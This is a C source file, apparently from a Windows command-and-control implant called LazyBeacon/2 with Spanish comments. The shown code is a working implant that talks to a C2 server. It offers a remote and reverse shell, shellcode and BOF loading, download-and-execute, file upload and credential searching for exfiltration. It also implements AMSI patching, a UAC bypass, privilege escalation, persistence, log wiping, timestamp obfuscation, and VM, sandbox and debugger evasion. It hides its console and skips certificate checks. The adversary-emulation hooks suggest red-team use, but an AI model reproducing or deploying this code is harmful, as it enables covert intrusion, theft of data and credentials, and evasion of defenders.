    if (url_port == 80 && is_https) url_port = 443;

    // ----- conectar -----
    HINTERNET hConnect = WinHttpConnect(hSession, UTF8ToWide(host), url_port, 0);
    if (!hConnect) goto cleanup_session;

    DWORD open_flags = is_https ? WINHTTP_FLAG_SECURE : 0;
    HINTERNET hRequest = WinHttpOpenRequest(hConnect, L"GET", UTF8ToWide(path),
                                            NULL, WINHTTP_NO_REFERER,
                                            WINHTTP_DEFAULT_ACCEPT_TYPES,
                                            open_flags);
    if (!hRequest) goto cleanup_connect;

    DWORD flags = SECURITY_FLAG_IGNORE_CERT_CN_INVALID |
                  SECURITY_FLAG_IGNORE_CERT_DATE_INVALID |
                  SECURITY_FLAG_IGNORE_UNKNOWN_CA;
    WinHttpSetOption(hRequest, WINHTTP_OPTION_SECURITY_FLAGS, &flags, sizeof(flags));

    if (!WinHttpSendRequest(hRequest, WINHTTP_NO_ADDITIONAL_HEADERS, 0,
                            WINHTTP_NO_REQUEST_DATA, 0, 0, 0))
        goto cleanup_request;

    if (!WinHttpReceiveResponse(hRequest, NULL))
        goto cleanup_request;

    // ----- leer respuesta -----
    unsigned char* buffer = NULL;
    DWORD total = 0, bytesRead = 0;
    BYTE tmp[8192];

    while (WinHttpReadData(hRequest, tmp, sizeof(tmp), &bytesRead) && bytesRead) {
        if (total + bytesRead > MAX_DOWNLOAD_SIZE) {
            free(buffer);
            buffer = NULL;
            goto cleanup_request;
        }
        unsigned char* newBuf = realloc(buffer, total + bytesRead);
        if (!newBuf) {
            free(buffer);
            buffer = NULL;
            goto cleanup_request;
        }
        buffer = newBuf;
        memcpy(buffer + total, tmp, bytesRead);
        total += bytesRead;
    }

    *fileSize = total;

cleanup_request:
    WinHttpCloseHandle(hRequest);
cleanup_connect:
    WinHttpCloseHandle(hConnect);
cleanup_session:
    WinHttpCloseHandle(hSession);
    return buffer;
}

BOOL DownloadFromURL(const char* url, const char* filepath) {
    printf("[*] Downloading from external URL: %s -> %s\n", url, filepath);
    fflush(stdout);

    // Do GET without authentication or encryption (it is external)
    char* response = retry_http_request(url, "GET", NULL, MAX_RETRIES);
    if (!response || strlen(response) == 0) {
        printf("[-] Failed to download from URL\n");
        fflush(stdout);
        return FALSE;
    }

    FILE* fp = fopen(filepath, "wb");
    if (!fp) {
        printf("[-] Cannot open %s for writing\n", filepath);
        fflush(stdout);
        free(response);
        return FALSE;
    }

    size_t len = strlen(response);
    fwrite(response, 1, len, fp);
    fclose(fp);
    free(response);

    printf("[+] File saved: %s\n", filepath);
    fflush(stdout);
    return TRUE;
}


char* encrypt_data(const char* data) {
    (void)data;
    return NULL;
}

BOOL isValidUUID(const char* uuid) {
    if (strlen(uuid) != 36) return FALSE;
    
    for (int i = 0; i < 36; i++) {
        if (i == 8 || i == 13 || i == 18 || i == 23) {
            if (uuid[i] != '-') return FALSE;
        } else {
            if (!isxdigit(uuid[i])) return FALSE;
        }
    }
    
    // Check version (must be 4)
    if (uuid[14] != '4') return FALSE;
    
    // Verificar variant (debe ser 8, 9, A o B)
    char variant = uuid[19];
    if (variant != '8' && variant != '9' && 
        variant != 'A' && variant != 'a' && 
        variant != 'B' && variant != 'b') {
        return FALSE;
    }
    
    return TRUE;
}

void deleteFilesDelay(void* arg) {
    char** files = (char**)arg;
    Sleep(65000); // Esperar 65 segundos (mismo timeout que Go)
    if (files[0]) {
        DeleteFileA(files[0]);
        free(files[0]);
    }
    if (files[1]) {
        DeleteFileA(files[1]);
        free(files[1]);
    }
    free(files);
}

void executeCommand(void* cmdPtr) {
    char* cmd = (char*)cmdPtr;
    if (cmd) {
        system(cmd);
        free(cmd);
    }
    _endthread();
}

void handleAtomic(char* command) {
    printf("[*] Handling atomic test: %s\n", command);
    fflush(stdout);

    // Verificar modo sigiloso
    if (stealthModeEnabled) {
        printf("[DEBUG] Stealth mode active. Skipping atomic test.\n");
        fflush(stdout);
        return;
    }

    // Extraer idAtomic
    const char* idAtomic = command + strlen("adversary:");
    if (!idAtomic || strlen(idAtomic) != 36) {
        printf("[-] Invalid id_atomic: %s\n", idAtomic ? idAtomic : "(null)");
        fflush(stdout);
        return;
    }

    // Validate UUID (basic format check)
    if (!isValidUUID(idAtomic)) {
        printf("[-] Invalid UUID format: %s\n", idAtomic);
        fflush(stdout);
        return;
    }

    char scriptName[64];
    char scriptPath[MAX_PATH];
    char cleanScriptName[64];
    char cleanScriptPath[MAX_PATH];

    // Construir nombres
    snprintf(scriptName, sizeof(scriptName), "atomic_test_%s.ps1", idAtomic);
    snprintf(cleanScriptName, sizeof(cleanScriptName), "atomic_clean_test_%s.ps1", idAtomic);

    // Obtener directorio actual
    if (!GetCurrentDirectoryA(MAX_PATH, scriptPath)) {
        printf("[-] Failed to get current directory\n");
        return;
    }
    int len = strlen(scriptPath);
    if (len > 0 && scriptPath[len-1] != '\\\\' && scriptPath[len-1] != '/') {
        strcat(scriptPath, "\\\\");
    }
    strcat(scriptPath, scriptName);

    // Limpiar script va a /temp
    GetTempPathA(MAX_PATH, cleanScriptPath);
    len = strlen(cleanScriptPath);
    if (len > 0 && cleanScriptPath[len - 1] != '\\\\' && cleanScriptPath[len - 1] != '/') {
        strcat(cleanScriptPath, "\\\\");
    }
    strcat(cleanScriptPath, cleanScriptName);

    // === 1. Descargar y ejecutar test script ===
    char downloadUrl[512];
    snprintf(downloadUrl, sizeof(downloadUrl), "%s%s/download/%s", C2_URL, MALEABLE, scriptName);

    printf("[*] Downloading test script: %s\n", downloadUrl);
    fflush(stdout);

    if (!DownloadFromURL(downloadUrl, scriptPath)) {
        printf("[-] Failed to download test script: %s\n", scriptName);
        fflush(stdout);
        return;
    }

    // Ofuscar timestamps
    obfuscateFileTimestamp(scriptPath);

    // Ejecutar: powershell -Command .\atomic_test_*.ps1
    char cmd[MAX_PATH];
    snprintf(cmd, sizeof(cmd), "powershell -Command .\\\\%s", scriptName);

    printf("[*] Executing test script: %s\n", cmd);
    fflush(stdout);

    // Ejecutar en hilo separado
    uintptr_t thread = _beginthread(executeCommand, 0, _strdup(cmd));
    if (thread == -1L) {
        printf("[-] Failed to start test script thread\n");
        fflush(stdout);
    }

    // === 2. Descargar y ejecutar cleanup script (opcional) ===
    snprintf(downloadUrl, sizeof(downloadUrl), "%s%s/download/%s", C2_URL, MALEABLE, cleanScriptName);

    printf("[*] Attempting to download cleanup script: %s\n", downloadUrl);
    fflush(stdout);

    if (DownloadFromURL(downloadUrl, cleanScriptPath)) {
        obfuscateFileTimestamp(cleanScriptPath);

        char cleanCmd[MAX_PATH];
        snprintf(cleanCmd, sizeof(cleanCmd), "powershell -Command .\\%s", cleanScriptName);

        printf("[*] Executing cleanup script: %s\n", cleanCmd);
        fflush(stdout);

        uintptr_t cleanThread = _beginthread(executeCommand, 0, _strdup(cleanCmd));
        if (cleanThread == -1L) {
            printf("[-] Failed to start cleanup script thread\n");
            fflush(stdout);
        }
    } else {
        printf("[D] Cleanup script not found or failed to download: %s\n", cleanScriptName);
        fflush(stdout);
    }

    // === 3. Schedule file deletion ===
    char* filesToDelete[2] = { _strdup(scriptPath), _strdup(cleanScriptPath) };
    if (filesToDelete[0] && filesToDelete[1]) {
        _beginthread((void(*)(void*))deleteFilesDelay, 0, filesToDelete);
    } else {
        if (filesToDelete[0]) free(filesToDelete[0]);
        if (filesToDelete[1]) free(filesToDelete[1]);
    }

    printf("[+] Atomic test initiated for: %s\n", idAtomic);
    fflush(stdout);
}

// === handleDownload: descarga del C2 al beacon ===
BOOL handleDownload(const char* command) {
    const char* filename = command + 9;  // "download:"
    if (!filename || !strlen(filename)) return FALSE;

    char downloadUrl[512];
    snprintf(downloadUrl, sizeof(downloadUrl), "%s%s/download/%s", C2_URL, MALEABLE, filename);

    char localPath[MAX_PATH];
    GetTempPathA(MAX_PATH, localPath);
    strcat(localPath, filename);

    if (DownloadFromURL(downloadUrl, localPath)) {
        obfuscateFileTimestamp(localPath);
        printf("[+] Downloaded: %s", localPath);
        return TRUE;
    }
    printf("[-] Failed to download: %s", downloadUrl);
    return FALSE;
}

void SerializeBeaconString(char* buffer, int* offset, const char* str) {
    int len = strlen(str);
    // Beacon serializa strings como: [DWORD len][bytes sin null]
    memcpy(buffer + *offset, &len, sizeof(int));
    *offset += sizeof(int);
    memcpy(buffer + *offset, str, len);
    *offset += len;
}

void BeaconDataSerializeString(char* buffer, int* offset, const char* str) {
    int len = strlen(str);
    memcpy(buffer + *offset, &len, sizeof(int));
    *offset += sizeof(int);
    memcpy(buffer + *offset, str, len);
    *offset += len;
}

void go(unsigned char * bof_data, int bof_size, char * args, int args_len) {
    char header[128];

    if (!args || args_len <= 0) {
        args = "";
        args_len = 0;
    }

    int header_len = snprintf(header, sizeof(header), "[BOF] %d bytes, args '%.*s'\n", bof_size, args_len, args);
    if (header_len > 0)
        bof_capture_append(header, (DWORD)header_len);
    printf("%s", header);
    fflush(stdout);

    // We no longer need manual alignment here - RunCOFF handles it
    int result = RunCOFF("go", bof_data, bof_size, (unsigned char*)args, args_len);

    snprintf(header, sizeof(header), "[BOF] RunCOFF result = %d\n", result);
    bof_capture_append(header, (DWORD)strlen(header));
    printf("%s", header);
    fflush(stdout);
}

int hooked()
{
    PDWORD functionAddress = (PDWORD)0;
    
    // Get ntdll base address
    HMODULE libraryBase = LoadLibraryA("ntdll");
    if (!libraryBase) {
        printf("Failed to load ntdll.dll\n");
        return 1;
    }

    PIMAGE_DOS_HEADER dosHeader = (PIMAGE_DOS_HEADER)libraryBase;
    PIMAGE_NT_HEADERS imageNTHeaders = (PIMAGE_NT_HEADERS)((DWORD_PTR)libraryBase + dosHeader->e_lfanew);

    // Locate export address table
    DWORD_PTR exportDirectoryRVA = imageNTHeaders->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT].VirtualAddress;
    PIMAGE_EXPORT_DIRECTORY imageExportDirectory = (PIMAGE_EXPORT_DIRECTORY)((DWORD_PTR)libraryBase + exportDirectoryRVA);

    // Offsets to list of exported functions and their names
    PDWORD addresOfFunctionsRVA = (PDWORD)((DWORD_PTR)libraryBase + imageExportDirectory->AddressOfFunctions);
    PDWORD addressOfNamesRVA = (PDWORD)((DWORD_PTR)libraryBase + imageExportDirectory->AddressOfNames);
    PWORD addressOfNameOrdinalsRVA = (PWORD)((DWORD_PTR)libraryBase + imageExportDirectory->AddressOfNameOrdinals);

    // Iterate through exported functions of ntdll
    for (DWORD i = 0; i < imageExportDirectory->NumberOfNames; i++)
    {
        // Resolve exported function name
        DWORD functionNameRVA = addressOfNamesRVA[i];
        DWORD_PTR functionNameVA = (DWORD_PTR)libraryBase + functionNameRVA;
        char* functionName = (char*)functionNameVA;
        
        // Resolve exported function address
        DWORD_PTR functionAddressRVA = addresOfFunctionsRVA[addressOfNameOrdinalsRVA[i]];
        functionAddress = (PDWORD)((DWORD_PTR)libraryBase + functionAddressRVA);

        // Syscall stubs start with these bytes
        unsigned char syscallPrologue[4] = { 0x4c, 0x8b, 0xd1, 0xb8 };

        // Only interested in Nt|Zw functions
        if ((strncmp(functionName, "Nt", 2) == 0 || strncmp(functionName, "Zw", 2) == 0))
        {
            // Check if the first 4 bytes of the exported function match the syscall prologue
            if (memcmp(functionAddress, syscallPrologue, 4) != 0) 
            {
                if (*((unsigned char*)functionAddress) == 0xE9) // first byte is a jmp instruction
                {
                    DWORD jumpTargetRelative = *((PDWORD)((char*)functionAddress + 1));
                    PDWORD jumpTarget = (PDWORD)((char*)functionAddress + 5 + jumpTargetRelative);  
                    char moduleNameBuffer[512] = {0};
                    if (GetMappedFileNameA(GetCurrentProcess(), jumpTarget, moduleNameBuffer, sizeof(moduleNameBuffer))) {
                        printf("Hooked: %s : %p into module %s\n", functionName, functionAddress, moduleNameBuffer);
                    } else {
                        printf("Hooked: %s : %p (failed to resolve target module)\n", functionName, functionAddress);
                    }
                }
                else
                {
                    printf("Potentially hooked: %s : %p\n", functionName, functionAddress);
                }
            }
        }
    }

    FreeLibrary(libraryBase);
    return 0;
}
// Main command handling function
void handleAdversary(char* command) {
    printf("[*] Handling adversary command: %s\n", command);
    fflush(stdout);

    // --- Variables iniciales ---
    // Static (bss) so a BOF's captured output (base64 desktop captures)
    // fits without growing the stack frame; single-threaded tasking loop.
    static char output[BOF_CAPTURE_MAX];
    output[0] = '\0';
    char error[1024] = {0};
    char id_atomic[37] = {0};
    char line[1024];
    size_t output_len = 0;
    char* hostname = GetHostname();
    char* ips = GetIPs();
    char* user = GetUsername();

    if (!hostname) hostname = strdup("unknown");
    if (!ips) ips = strdup("unknown");
    if (!user) user = strdup("unknown");

    if (strncmp(command, "stealth_off", 11) == 0) {
        stealthModeEnabled = 0;
        snprintf(output, sizeof(output), "Stealth mode disabled.");
        goto send_response;
    }

    if (strncmp(command, "stealth_on", 10) == 0) {
        stealthModeEnabled = 1;
        snprintf(output, sizeof(output), "Stealth mode enabled.");
        goto send_response;
    }

    // --- Stealth mode check ---
    if (stealthModeEnabled) {
        printf("[DEBUG] Stealth mode is active. Skipping command execution.\n");
        fflush(stdout);
        snprintf(error, sizeof(error), "Stealth mode active");
        goto send_response;
    }


    printf("[+] Command to execute: %s\n", command);
    fflush(stdout);

    // --- Comandos de control ---
    if (strncmp(command, "adversary:", 10) == 0) {
        handleAtomic(command);
        goto send_response;
    }



    if (strcmp(command, "selfdestruct") == 0 || strncmp(command, "terminate:", 10) == 0) {
        snprintf(output, sizeof(output), "Self-destruct initiated.");
        _beginthread((void(*)(void*))selfDestruct, 0, NULL);
        goto send_response;
    }

    if (strcmp(command, "restart:") == 0) {
        snprintf(output, sizeof(output), "Restarting client.");
        restartClient();
        goto send_response;
    }

    if (strcmp(command, "discover:") == 0) {
        if (InterlockedCompareExchange(&discoveryRunning, 1, 0) == 0) {
            _beginthread(discover_worker, 0, NULL);
            snprintf(output, sizeof(output), "Network discovery started");
        } else {
            snprintf(output, sizeof(output), "Network discovery already running. Hosts: %s",
                    discoveredLiveHosts ? discoveredLiveHosts : "pending");
        }
        goto send_response;
    }

    if (strcmp(command, "debug") == 0) {
        BOOL isDebug = checkDebuggers();
        snprintf(output, sizeof(output), "Debugger detected: %s", isDebug ? "yes" : "no");
        goto send_response;
    }

    if (strncmp(command, "syscalls", 8) == 0 && (command[8] == 0 || command[8] == ' ')) {
        const char* origin_arg = command + 8;
        while (*origin_arg == ' ') origin_arg++;
        BOOL origin_ok = TRUE;
        if (*origin_arg) origin_ok = set_syscall_origin(origin_arg);
        snprintf(output, sizeof(output),
                 "syscall_origin=%s tprtdll_stubs=%lu last_ssn=0x%lX mode=%s%s",
                 syscall_origin_effective(),
                 (unsigned long)g_tprtStubCount,
                 (unsigned long)__syscall_ssn,
                 syscall_origin_mode_name(g_syscallOriginMode),
                 origin_ok ? "" : " (unknown mode, use auto|tprtdll|ntdll)");
        goto send_response;
    }

    if (strncmp(command, "isvm", 4) == 0) {
        if (isVMByMAC()) {
            snprintf(output, sizeof(output), "This is a VM");
        } else {
            snprintf(output, sizeof(output), "This is not a VM");
        }
        goto send_response;
    }

    if (strncmp(command, "sandbox", 7) == 0) {
        if (isSandboxEnvironment()) {
            snprintf(output, sizeof(output), "This is a sandbox environment");
        } else {
            snprintf(output, sizeof(output), "This is not a sandbox environment");
        }
        goto send_response;
    }
    if (strncmp(command, "persist:", 8) == 0) {
        if (ensurePersistence()) {
            snprintf(output, sizeof(output), "Persist works");
        } else {
            snprintf(output, sizeof(output), "Not Persist :(");
        }
        goto send_response;
    }
    if (strcmp(command, "amsi:") == 0) {
        if (patchAMSI()) {
            snprintf(output, sizeof(output), "AMSI bypass successful.");
        } else {
            snprintf(output, sizeof(output), "AMSI bypass failed.");
        }
        goto send_response;
    }

    if (strcmp(command, "privilege_escalation") == 0) {
        tryPrivilegeEscalation();
        snprintf(output, sizeof(output), "Privilege escalation attempted.");
        goto send_response;
    }

    if (strcmp(command, "info") == 0) {
        snprintf(output, sizeof(output),
            "Host: %s\nIPs: %s\nUser: %s\nArch: x64\nOS: Windows",
            hostname, ips, user);
        goto send_response;
    }

    // --- Remote execution commands ---
    if (strncmp(command, "shell:", 6) == 0) {
        char* cmd = command + 6;
        char* result = exec_cmd(cmd);
        if (result) {
            strncpy(output, result, sizeof(output) - 1);
            free(result);
        } else {
            strncpy(error, "Command execution failed", sizeof(error) - 1);
        }
        goto send_response;
    }

    if (strncmp(command, "shellcode:", 10) == 0) {
        char* url = _strdup(command + 10);
        if (!url) {
            printf("[-] executeLoader: _strdup failed\n");
            return;
        }

        HANDLE hThread = (HANDLE)_beginthreadex(NULL, 0, (unsigned int (__stdcall *)(void *))executeLoader, url, 0, NULL);
        if (hThread == NULL) {
            printf("[-] executeLoader: Failed to create thread\n");
            free(url);
        } else {
            printf("[+] executeLoader: Thread created, handle %p\n", hThread);
            CloseHandle(hThread);  // Detaches
        }
        snprintf(output, sizeof(output), "Shellcode loading: %s", command + 10);
        goto send_response;
    }

    if (strncmp(command, "upload:", 7) == 0) {
        const char* filePath = command + 7;
        if (!filePath || !strlen(filePath)) {
            printf("[-] Invalid upload command\n");
            goto send_response;
        }

        if (!FileExistsA(filePath)) {
            printf("[-] File not found: %s\n", filePath);
            goto send_response;
        }

        // === Usa la URL correcta ===
        char uploadUrl[512];
        snprintf(uploadUrl, sizeof(uploadUrl), "%s%s/upload", C2_URL, MALEABLE);

        if (UploadFileToC2(uploadUrl, filePath)) {
            printf("[+] Uploaded: %s\n", filePath);
            snprintf(output, sizeof(output), "Uploaded: %s", filePath);
        } else {
            printf("[-] Upload failed: %s\n", filePath);
            snprintf(error, sizeof(error), "Upload failed: %s", filePath);
        }
        goto send_response;
    }

    if (strncmp(command, "download_exec:", 14) == 0) {
        char* rest = command + 14;
        char* filepath = strtok(rest, ",");
        char* url = strtok(NULL, ",");

        if (url && filepath) {
            if (downloadAndExecute(url, filepath)) {
                snprintf(output, sizeof(output), "downloadAndExecute: %s -> %s", url, filepath);
            } else {
                snprintf(error, sizeof(error), "downloadAndExecute failed: %s", url);
            }
        } else {
            snprintf(error, sizeof(error), "Invalid format: download_exec:<target>,<url>");
        }
        goto send_response;
    }
    if (strncmp(command, "download:", 9) == 0) {
        if (handleDownload(command)) {
            snprintf(output, sizeof(output), "Downloaded: %s", command + 9);
        } else {
            snprintf(error, sizeof(error), "Download failed");
        }
        goto send_response;
    }

    if (strncmp(command, "rev:", 4) == 0) {
        char* host = strtok(command + 4, ":");
        char* port_str = strtok(NULL, ":");
        if (host && port_str) {
            ReverseArgs* args = (ReverseArgs*)malloc(sizeof(ReverseArgs));
            if (!args) {
                snprintf(error, sizeof(error), "Mem fail");
                goto send_response;
            }
            strncpy(args->host, host, 31);
            args->host[31] = '\0';
            args->port = atoi(port_str);

            // Lanza hilo desacoplado
            uintptr_t tid = _beginthread(ReverseShell, 0, args);
            if (tid == -1L) {
                free(args);
                snprintf(error, sizeof(error), "Thread fail");
            } else {
                snprintf(output, sizeof(output), "Reverse shell started: %s:%d (tid=%u)", host, args->port, (unsigned int)tid);
            }
        } else {
            snprintf(error, sizeof(error), "Invalid rev format");
        }
        goto send_response;
    }
    if (strncmp(command, "migrate:", 8) == 0) {
        char* rest = command + 8;
        char* target = strtok(rest, ",");
        char* payload = strtok(NULL, ",");

        if (target && payload) {
            overWrite(target, payload);
            snprintf(output, sizeof(output), "Migration to %s initiated", target);
        } else {
            snprintf(error, sizeof(error), "Usage: migrate:<target.exe>,<payload.exe|url>");
        }
        goto send_response;
    }

    // --- Persistence and obfuscation ---
    if (strncmp(command, "uac_bypass:", 11) == 0) {
        const char* payload = command + 11;
        if (executeUACBypass(payload)) {
            snprintf(output, sizeof(output), "UAC bypass attempted successfully");
        } else {
            snprintf(error, sizeof(error), "UAC bypass failed");
        }
        goto send_response;
    }

    if (strncmp(command, "obfuscate:", 10) == 0) {
        char* path = command + 10;
        if (strlen(path) == 0) {
            snprintf(output, sizeof(output), "Error: No path specified");
            goto send_response;
        }
        obfuscateFileTimestamps(path, 0);
        snprintf(output, sizeof(output), "File timestamps obfuscated in %s", path);
        goto send_response;
    }

    if (strncmp(command, "cleanlogs", 9) == 0) {
        cleanSystemLogs();
        snprintf(output, sizeof(output), "System logs cleaned (attempted)");
        goto send_response;
    }

    // --- Red y proxy ---
    if (strncmp(command, "proxy:", 6) == 0) {
        char* arg = command + 6;
        char* listenAddr = strtok(arg, ":");
        char* listenPort = strtok(NULL, ":");
        char* targetAddr = strtok(NULL, ":");
        char* targetPort = strtok(NULL, ":");

        if (listenAddr && listenPort && targetAddr && targetPort) {
            char listen[64], target[64];
            snprintf(listen, sizeof(listen), "%s:%s", listenAddr, listenPort);
            snprintf(target, sizeof(target), "%s:%s", targetAddr, targetPort);
            startProxy(listen, target);
            snprintf(output, sizeof(output), "Proxy started: %s -> %s", listen, target);
        } else {
            snprintf(error, sizeof(error), "proxy: invalid format");
        }
        goto send_response;
    }

    if (strncmp(command, "stop_proxy:", 11) == 0) {
        char* listenAddr = command + 11;
        stopProxy(listenAddr);
        snprintf(output, sizeof(output), "Proxy stopped: %s", listenAddr);
        goto send_response;
    }

    if (strncmp(command, "socks:", 6) == 0) {
        int port = atoi(command + 6);
        if (port > 0 && port <= 65535 && startSocks(port)) {
            snprintf(output, sizeof(output), "SOCKS_READY %d", port);
        } else {
            snprintf(error, sizeof(error), "socks: failed to start on %d", port);
        }
        goto send_response;
    }

    if (strncmp(command, "stop_socks:", 11) == 0) {
        int port = atoi(command + 11);
        if (stopSocks(port)) {
            snprintf(output, sizeof(output), "SOCKS_STOPPED %d", port);
        } else {
            snprintf(error, sizeof(error), "stop_socks: no listener on %d", port);
        }
        goto send_response;
    }

    // --- Escaneo ---
    if (strncmp(command, "portscan:", 9) == 0) {
        char* target = command + 9;
        if (strlen(target) == 0) {
            // Usa rhost por defecto si no especifica
            target = lazyconf.rhost;
        }

        // You use the lazyconf ports
        PortScannerArgs* args = malloc(sizeof(PortScannerArgs));
        strcpy(args->targetIP, target);
        memcpy(args->ports, lazyconf.ports, lazyconf.num_ports * sizeof(int));
        args->numPorts = lazyconf.num_ports;

        _beginthread(PortScannerWrapper, 0, args);

        snprintf(output, sizeof(output), "Port scan started on %s", target);
        goto send_response;
    }

    if (strncmp(command, "exfil:", 6) == 0) {
        const char* path = command + 6;
        char* creds = searchCredentials(path);
        if (creds) {
            strncpy(output, creds, sizeof(output) - 1);
            free(creds);
        } else {
            strncpy(error, "No credentials found", sizeof(error) - 1);
        }
        goto send_response;
    }
    if (strncmp(command, "compressdir:", 12) == 0) {
        char* dir_path = command + 12;
        if (compressDirectory(dir_path)) {
            snprintf(output, sizeof(output), "Directory compressed: %s.zip", dir_path);
        } else {
            snprintf(error, sizeof(error), "Failed to compress directory");
        }
        goto send_response;
    }

    if (strncmp(command, "netconfig:", 10) == 0) {
        char* result = getNetworkConfig();
        if (result) {
            strncpy(output, result, sizeof(output) - 1);
            free(result);
        } else {
            strncpy(error, "Failed to get network config", sizeof(error) - 1);
        }
        goto send_response;
    }

    // --- Simulation and utilities ---
    if (strncmp(command, "simulate:", 9) == 0) {
        _beginthread(simulateLegitimateTraffic, 0, NULL);
        snprintf(output, sizeof(output), "Simulated legitimate traffic started");
        goto send_response;
    }

    if (strncmp(command, "softenum:", 9) == 0) {
        char* soft = GetUsefulSoftware();
        if (soft && strlen(soft) > 0) {
            snprintf(output, sizeof(output), "Useful software: %s", soft);
            free(soft);
        } else {
            snprintf(output, sizeof(output), "No useful software found");
        }
        goto send_response;
    }

    if (strncmp(command, "load_module:", 12) == 0) {
        char* url = command + 12;
        LoadModuleFromURL(url);
        snprintf(output, sizeof(output), "Module loaded: %s", url);
        goto send_response;
    }

    if (strncmp(command, "bof:", 4) == 0) {
        char * bof_path = command + 4;
        char * args = strchr(bof_path, ' ');
        if (args) *args++ = 0;

        DWORD bof_size = 0;
        unsigned char * bof_b64 = DownloadToBuffer(bof_path, &bof_size);
        if (!bof_b64 || bof_size == 0) {
            snprintf(error, sizeof(error), "Failed to download BOF: %s", bof_path);
            goto send_response;
        }

        DWORD obj_size = 0;
        unsigned char * bof_data = bof_base64_decode(bof_b64, bof_size, &obj_size);
        free(bof_b64);
        if (!bof_data || obj_size == 0) {
            snprintf(error, sizeof(error), "Failed to decode BOF object: %s", bof_path);
            goto send_response;
        }

        bof_capture_reset();
        go(bof_data, obj_size, args, args ? strlen(args) : 0);
        bof_capture_end();
        free(bof_data);

        if (g_bof_capture && g_bof_capture_len > 0) {
            size_t copy_len = (g_bof_capture_len < sizeof(output) - 1)
                ? g_bof_capture_len
                : sizeof(output) - 1;
            memcpy(output, g_bof_capture, copy_len);
            output[copy_len] = '\0';
            output_len = copy_len;
        } else {
            snprintf(output, sizeof(output), "BOF executed with no captured output");
        }
        goto send_response;
    }

    if (strncmp(command, "hook:", 5) == 0) {
        hooked();
        snprintf(output, sizeof(output), "get syscalls hooked");
        goto send_response;
    }

    // --- Comando por defecto: ejecutar en shell ---
    printf("[*] Executing system command: %s\n", command);
    fflush(stdout);
    
    FILE* pipe = _popen(command, "r");
    if (pipe) {
        while (fgets(line, sizeof(line), pipe) && 
            output_len < sizeof(output) - 1) {
            
            size_t line_len = strlen(line);
            size_t available = sizeof(output) - output_len - 1;
            
            if (line_len <= available) {
                memcpy(output + output_len, line, line_len);
                output_len += line_len;
            } else {
                // Copiar lo que quepa
                memcpy(output + output_len, line, available);
                output_len += available;
                break;
            }
        }
        
        output[output_len] = '\0';
        
        int result = _pclose(pipe);
        if (result == -1) {
            snprintf(error, sizeof(error), "Error closing pipe: %s", command);
        }
    } else {
        snprintf(error, sizeof(error), "Failed to execute: %s (GetLastError: %lu)", 
                command, GetLastError());
    }

send_response:
   cJSON *json_obj = cJSON_CreateObject();
    if (!json_obj) {
        printf("[-] Failed to create JSON object\n");
        goto send_response;
    }

    cJSON_AddStringToObject(json_obj, "id", g_client_id);
    cJSON_AddStringToObject(json_obj, "output", output && strlen(output) > 0 ? output : "Command executed with no output");
    cJSON_AddStringToObject(json_obj, "error", error ? error : "");
    cJSON_AddStringToObject(json_obj, "hostname", hostname ? hostname : "unknown");
    cJSON_AddStringToObject(json_obj, "ips", ips ? ips : "unknown");
    cJSON_AddStringToObject(json_obj, "user", user ? user : "unknown");
    cJSON_AddNumberToObject(json_obj, "pid", (double)GetCurrentProcessId());
    cJSON_AddStringToObject(json_obj, "client", g_client_id);
    cJSON_AddStringToObject(json_obj, "command", command ? command : "unknown");
    cJSON_AddStringToObject(json_obj, "discovered_ips", discoveredLiveHosts ? discoveredLiveHosts : "");
    cJSON_AddStringToObject(json_obj, "result_portscan", portScanResults ? portScanResults : "");
    cJSON_AddStringToObject(json_obj, "result_pwd", result_pwd ? result_pwd : "");


    printf("[DEBUG] Variables antes del JSON:\n");
    printf("[DEBUG] id_atomic: '%s'\n", id_atomic ? id_atomic : "NULL");
    printf("[DEBUG] output: '%s'\n", output ? output : "NULL");
    printf("[DEBUG] error: '%s'\n", error ? error : "NULL");
    printf("[DEBUG] hostname: '%s'\n", hostname ? hostname : "NULL");
    printf("[DEBUG] ips: '%s'\n", ips ? ips : "NULL");
    printf("[DEBUG] user: '%s'\n", user ? user : "NULL");
    printf("[DEBUG] command: '%s'\n", command ? command : "NULL");
    printf("[DEBUG] discoveredLiveHosts: '%s'\n", discoveredLiveHosts ? discoveredLiveHosts : "NULL");
    printf("[DEBUG] portScanResults: '%s'\n", portScanResults ? portScanResults : "NULL");
    printf("[DEBUG] result_pwd: '%s'\n", result_pwd ? result_pwd : "NULL");
    fflush(stdout);

    char *json_str = cJSON_PrintUnformatted(json_obj);
    snprintf(error, sizeof(error), "[?]JSON object\n: %s", json_str);
    fflush(stdout);
    cJSON_Delete(json_obj);
    if (!json_str) {
        printf("[-] Failed to print JSON\n");
        fflush(stdout);
        goto send_response;
    }

    
    if (lb2_send_report(json_str) != 0) {
        printf("[-] LazyBeacon/2 report failed\n");
        fflush(stdout);
    }

    
    cJSON_free(json_str);  

    if (hostname) free(hostname);
    if (ips) free(ips);
    if (user) free(user);
}
// main.c
int main() {
    printf("[*] main niam...\n");
    fflush(stdout);
    srand(time(NULL));
    xor_string((char*)OBF_TARGET_PROCESS, sizeof(OBF_TARGET_PROCESS)-1, XOR_KEY);
    xor_string((char*)OBF_USER_AGENT, sizeof(OBF_USER_AGENT)-1, XOR_KEY);
    ShowWindow(GetConsoleWindow(), SW_HIDE);
    InitializeTprtSyscalls();
    const char* origin_env = getenv("LZ_SYSCALL_ORIGIN");
    if (origin_env && *origin_env && !set_syscall_origin(origin_env)) {
        printf("[-] LZ_SYSCALL_ORIGIN: unknown mode '%s' (auto|tprtdll|ntdll)\n", origin_env);
        fflush(stdout);
    }
    init_client_id();
    printf("[D] runtime client id: %s (path: %s)\n", g_client_id, g_c2_path);
    fflush(stdout);
    // Load configuration
    if (!load_lazyconf()) {
        printf("[-] Using fallback config (failed to reach C2 at %ls:%d)\n", LC2_HOST, C2_PORT);
        fflush(stdout);

        lazyconf.reverse_shell_port = 5555;

        strncpy(lazyconf.debug_implant, "False", sizeof(lazyconf.debug_implant) - 1);
        lazyconf.debug_implant[sizeof(lazyconf.debug_implant) - 1] = '\0';

        // Si no hay puertos definidos, usar puertos por defecto
        if (lazyconf.num_ports == 0) {
            int default_ports[] = {22, 80, 443, 445, 3389};
            lazyconf.num_ports = 5;
            memcpy(lazyconf.ports, default_ports, sizeof(default_ports));
        }

        // Si no hay rhost definido, usar LC2_HOST como fallback (pero es wchar_t, hay que convertir)
        if (strlen(lazyconf.rhost) == 0) {
            wcstombs(lazyconf.rhost, LC2_HOST, sizeof(lazyconf.rhost) - 1);
            lazyconf.rhost[sizeof(lazyconf.rhost) - 1] = '\0';
        }
    }

    // Inicializar contexto AES
    // Inicializar ruta actual
    char pwd[MAX_PATH];
